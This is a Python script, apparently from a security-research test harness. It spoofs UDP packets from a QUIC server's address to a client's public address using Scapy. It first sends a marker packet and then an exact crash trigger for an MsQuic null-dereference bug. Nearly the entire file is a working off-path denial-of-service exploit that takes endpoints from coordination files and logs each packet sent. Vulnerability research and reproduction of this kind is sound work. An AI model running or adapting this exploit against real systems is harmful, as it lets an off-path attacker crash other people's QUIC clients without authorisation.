#!/usr/bin/env python3
"""Send a harmless peer-spoof marker, then the exact MsQuic trigger if marker arrives."""
import json, os, pathlib, subprocess, time
from scapy.all import Ether, IP, UDP, Raw, sendp, get_if_hwaddr, getmacbyip

OUT=pathlib.Path("msquic-internet-results/attacker"); OUT.mkdir(parents=True,exist_ok=True)
COORD="security-research/msquic-v2-retry-null-deref/nettest-coord.py"
def wait(name,path,timeout="600"):
    subprocess.run(["python3",COORD,"wait",name,str(path),timeout],check=True)
server_path=OUT/"server.json"; mapping_path=OUT/"mapping.json"
wait("server.json",server_path); wait("mapping.json",mapping_path)
server=json.loads(server_path.read_text()); target=json.loads(mapping_path.read_text())
client_ready=OUT/"client-ready.json"; wait("client-ready.json",client_ready)
attacker_ip=subprocess.check_output(["curl","-4","-fsS","https://api.ipify.org"],text=True,timeout=15).strip()
server_ip=server["server_ip"]; client_ip=target["client_public_ip"]
server_port=int(server["server_port"]); client_port=int(target["client_public_port"])
if attacker_ip==client_ip:
    raise SystemExit(f"FAIL: attacker and client public IP identical: {attacker_ip}")
route=subprocess.check_output(["route","-n","get","default"],text=True)
iface=next((x.split(":",1)[1].strip() for x in route.splitlines() if x.strip().startswith("interface:")),None)
gateway=next((x.split(":",1)[1].strip() for x in route.splitlines() if x.strip().startswith("gateway:")),None)
if not iface or not gateway: raise SystemExit("FAIL: no default interface")
dmac=getmacbyip(gateway)
if not dmac: raise SystemExit("FAIL: cannot resolve gateway MAC")
smac=get_if_hwaddr(iface)
records=[]
def send(payload,label):
    frame=Ether(src=smac,dst=dmac)/IP(src=server_ip,dst=client_ip,ttl=64,id=0x2668 if label=="exploit" else 0x2667)/UDP(sport=server_port,dport=client_port)/Raw(load=payload)
    parsed=Ether(bytes(frame))
    row={"label":label,"attacker_public_ip":attacker_ip,"spoofed_source":f"{server_ip}:{server_port}","target":f"{client_ip}:{client_port}","payload_hex":payload.hex(),"frame_bytes":len(bytes(frame)),"ipv4_checksum":hex(parsed[IP].chksum),"udp_checksum":hex(parsed[UDP].chksum),"method":"Scapy L2 sendp"}
    print("ATTACK_PACKET="+json.dumps(row,sort_keys=True),flush=True)
    sendp(frame,iface=iface,count=1,verbose=False)
    records.append(row)
send(b"OFFPATH-MARKER","marker")
marker_copy=OUT/"marker-received.json"
deadline=time.time()+20
# Use rendezvous branch because marker receipt is produced by the raw sniffer on target.
while time.time()<deadline:
    try:
        wait("marker-received.json",marker_copy,"2")
        break
    except subprocess.CalledProcessError:
        time.sleep(1)
if not marker_copy.exists():
    (OUT/"attacker-result.json").write_text(json.dumps({"marker_received":False,"records":records},indent=2)+"\n")
    raise SystemExit("FAIL: spoofed marker not observed at target; do not send crash trigger")
send(bytes.fromhex("806b3343cf0000"),"exploit")
(OUT/"attacker-result.json").write_text(json.dumps({"marker_received":True,"records":records},indent=2)+"\n")
print("SPOOF_MARKER_CONFIRMED_AND_EXPLOIT_SENT=1",flush=True)
